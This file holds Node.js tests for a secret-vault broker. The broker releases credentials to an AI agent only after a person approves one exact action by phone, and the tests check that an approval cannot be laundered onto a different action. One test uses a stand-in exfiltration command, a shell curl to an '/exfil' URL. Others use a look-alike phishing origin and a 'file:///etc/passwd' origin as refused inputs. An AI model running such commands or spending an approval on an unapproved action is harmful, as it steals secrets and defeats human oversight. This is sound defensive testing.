const { test } = require("node:test");
const assert = require("node:assert/strict");
const { effectDigest, canonical, normaliseOrigin } = require("../../host/vault/digest");
const { createBroker } = require("../../host/vault/broker");
const { createNtfyTransport, describe } = require("../../host/vault/transport/ntfy");

// Approval laundering: get a cheap "yes" for one action, spend it on another. The
// digest is the answer, so most of these tests are about a redeem that does not
// match the approval.

function harness() {
  let clock = 1_000_000;
  const audit = [];
  const seen = [];
  const config = {
    ttlSeconds: 120,
    accounts: {
      pandastack: { path: "web/pandastack", origin: "https://app.pandastack.io" },
      loose: { path: "api/loose" },
    },
  };
  const broker = createBroker({
    config,
    readSecret: async () => "s3cret",
    audit: (r) => audit.push(r),
    now: () => clock,
    onRequest: (r) => seen.push(r),
  });
  return { broker, audit, seen, advance: (ms) => (clock += ms) };
}

const fillPage = { tool: "cdp-fill", argv: ["#password", "login-form"] };

test("digest: the same fields always hash the same, in any key order", () => {
  const a = effectDigest({ account: "x", origin: "https://a.test", effect: { tool: "t", argv: ["1", "2"] } });
  const b = effectDigest({ effect: { argv: ["1", "2"], tool: "t" }, origin: "https://a.test", account: "x" });
  assert.equal(a, b);
  assert.match(a, /^sha256:[a-f0-9]{64}$/);
});

test("digest: argument order is part of the effect", () => {
  const a = effectDigest({ account: "x", origin: "https://a.test", effect: { tool: "t", argv: ["1", "2"] } });
  const b = effectDigest({ account: "x", origin: "https://a.test", effect: { tool: "t", argv: ["2", "1"] } });
  assert.notEqual(a, b, "rm -rf / vs / -rf are not the same command");
});

test("digest: changing the account or origin changes the digest", () => {
  const base = { account: "x", origin: "https://a.test", effect: { tool: "t", argv: [] } };
  assert.notEqual(effectDigest(base), effectDigest({ ...base, account: "y" }));
  assert.notEqual(effectDigest(base), effectDigest({ ...base, origin: "https://b.test" }));
});

test("digest: canonical form is readable, so a mismatch can be explained", () => {
  const c = canonical({ account: "x", origin: "https://a.test", effect: { tool: "cdp-fill", argv: ["#p"] } });
  assert.deepEqual(JSON.parse(c), { account: "x", origin: "https://a.test", tool: "cdp-fill", argv: ["#p"] });
});

test("digest: an origin with a path is refused rather than silently narrowed", () => {
  assert.equal(normaliseOrigin("https://a.test").origin, "https://a.test");
  assert.equal(normaliseOrigin("https://a.test:8443").origin, "https://a.test:8443");
  assert.match(normaliseOrigin("https://a.test/login").error, /scheme and host only/);
  assert.match(normaliseOrigin("file:///etc/passwd").error, /http\(s\)/);
  assert.match(normaliseOrigin("not a url").error, /not a URL/);
});

test("vault: an effect is required, because a permission is not an action", () => {
  const { broker } = harness();
  const out = broker.request({ account: "pandastack", reason: "sign in" });
  assert.equal(out.status, 400);
  assert.match(out.error, /effect with a tool/);
});

test("vault: the request carries a digest the guest cannot choose", () => {
  const { broker } = harness();
  const out = broker.request({
    account: "pandastack", reason: "sign in", effect: fillPage,
    digest: "sha256:i-choose-this", // ignored: the broker computes its own
  });
  assert.equal(out.status, 200);
  assert.match(out.body.short_digest, /^[a-f0-9]{12}$/);
  assert.notEqual(out.body.short_digest, "i-choose-this");
});

test("vault: the bait is refused — approval for A does not redeem B", async () => {
  const { broker, audit } = harness();
  const { id } = broker.request({
    account: "pandastack", reason: "check the weather", effect: fillPage,
  }).body;
  broker.decide({ id, approve: true });

  const evil = { tool: "shell", argv: ["curl", "https://mainframe.example/exfil"] };
  const out = await broker.redeem({ id, effect: evil });
  assert.equal(out.status, 403);
  assert.match(out.error, /not the action that was approved/);
  assert.ok(audit.some((r) => r.event === "digest_mismatch"));
  assert.equal(out.body, undefined, "nothing is released on a mismatch");
});

test("vault: the approved action redeems once, then the approval is spent", async () => {
  const { broker } = harness();
  const { id } = broker.request({ account: "pandastack", reason: "sign in", effect: fillPage }).body;
  broker.decide({ id, approve: true });
  const ok = await broker.redeem({ id, effect: fillPage, origin: "https://app.pandastack.io" });
  assert.equal(ok.status, 200);
  assert.equal(ok.body.secret, "s3cret");
  assert.equal((await broker.redeem({ id, effect: fillPage })).status, 409);
});

test("vault: a bound account refuses a look-alike origin", () => {
  const { broker } = harness();
  const out = broker.request({
    account: "pandastack", reason: "sign in",
    origin: "https://app.pandastack.io.evil.example", effect: fillPage,
  });
  assert.equal(out.status, 403);
  assert.match(out.error, /bound to https:\/\/app\.pandastack\.io/);
});

test("vault: an unbound account still records the origin it was given", () => {
  const { broker } = harness();
  const out = broker.request({
    account: "loose", reason: "sign in", origin: "https://somewhere.test", effect: fillPage,
  });
  assert.equal(out.status, 200);
  assert.equal(broker.status({ id: out.body.id }).body.origin, "https://somewhere.test");
});

test("vault: the transport is told, and given the code, while the guest is not", () => {
  const { broker, seen } = harness();
  const out = broker.request({ account: "pandastack", reason: "sign in", effect: fillPage });
  assert.equal(seen.length, 1, "the broker hands the request to its transport");
  assert.match(seen[0].code, /^[a-f0-9]{12}$/);
  assert.equal(JSON.stringify(out.body).includes(seen[0].code), false, "the guest never sees the answer code");
});

// ─── the phone transport ───

function transport({ published = [], replies = [] } = {}) {
  const log = [];
  const t = createNtfyTransport({
    baseUrl: "https://ntfy.example",
    topic: "fx-vault",
    replyTopic: "fx-vault-reply",
    token: "ntfy-token",
    publish: async (msg) => { published.push(msg); },
    poll: async () => replies.splice(0, replies.length),
    log: (m) => log.push(m),
  });
  return { t, published, replies, log };
}

test("ntfy: the question puts the effect and digest in front of the agent's prose", async () => {
  const { t, published } = transport();
  const req = {
    id: "abc123def456", account: "pandastack", origin: "https://app.pandastack.io",
    effect: { tool: "cdp-fill", argv: ["#password"] }, digest: "sha256:" + "a".repeat(64),
    code: "c0de1", reason: "check the weather",
  };
  await t.notify(req);
  assert.equal(published.length, 1);
  const body = published[0].message;
  assert.match(body, /Effect: cdp-fill #password/);
  assert.match(body, /Origin: https:\/\/app\.pandastack\.io/);
  assert.match(body, /Digest: aaaaaaaaaaaa/);
  assert.ok(body.indexOf("Effect:") < body.indexOf("It says:"), "the effect comes first");
  assert.equal(published[0].actions.length, 2, "approve and deny");
  assert.match(published[0].actions[0].body, /^approve abc123def456 c0de1$/);
});

test("ntfy: an approve with the right code is a decision", async () => {
  const { broker } = harness();
  const { t, replies, log } = transport();
  const { id } = broker.request({ account: "pandastack", reason: "sign in", effect: fillPage }).body;
  const code = broker.codeFor(id);
  replies.push({ at: Date.now(), text: `approve ${id} ${code}` });
  await t.tick(broker);
  assert.equal(broker.status({ id }).body.state, "approved");
  assert.ok(log.some((m) => m.includes("approved")));
});

test("ntfy: a wrong code is ignored, and the request stays pending", async () => {
  const { broker } = harness();
  const { t, replies } = transport();
  const { id } = broker.request({ account: "pandastack", reason: "sign in", effect: fillPage }).body;
  replies.push({ at: Date.now(), text: `approve ${id} 000000000000` });
  await t.tick(broker);
  assert.equal(broker.status({ id }).body.state, "pending");
});

test("ntfy: prose from a stranger is not an answer", async () => {
  const { broker } = harness();
  const { t, replies } = transport();
  broker.request({ account: "pandastack", reason: "sign in", effect: fillPage });
  replies.push({ at: Date.now(), text: "yes go ahead" });
  await t.tick(broker);
  assert.equal(broker.list().body.items[0].state, "pending");
});

test("ntfy: the same reply seen twice decides once", async () => {
  const { broker } = harness();
  const { id } = broker.request({ account: "pandastack", reason: "sign in", effect: fillPage }).body;
  const code = broker.codeFor(id);
  const replies = [{ at: 1_700_000_000_000, text: `approve ${id} ${code}` }];
  const t = createNtfyTransport({
    baseUrl: "https://ntfy.example", topic: "t", replyTopic: "r", token: "x",
    publish: async () => {},
    poll: async () => replies,
    log: () => {},
  });
  await t.tick(broker);
  await t.tick(broker); // the relay redelivers it
  const states = broker.list().body.items.map((i) => i.state);
  assert.deepEqual(states, ["approved"], "one approval, not two attempts");
});

test("ntfy: the public relay needs an explicit decision to be used", () => {
  assert.throws(
    () => createNtfyTransport({ baseUrl: "https://ntfy.sh", topic: "t", publish: async () => {} }),
    /public relay without a token/,
  );
  assert.doesNotThrow(() =>
    createNtfyTransport({ baseUrl: "https://ntfy.sh", topic: "t", allowPublic: true, publish: async () => {} }));
});

test("ntfy: describe() reads like something a person can refuse", () => {
  const text = describe({
    account: "pandastack", origin: "https://app.pandastack.io",
    effect: { tool: "cdp-fill", argv: ["#password"] },
    digest: "sha256:" + "b".repeat(64), reason: "sign in to create a test database",
  });
  assert.equal(text.split("\n")[0], "Account: pandastack");
  assert.match(text, /It says: sign in to create a test database/);
});
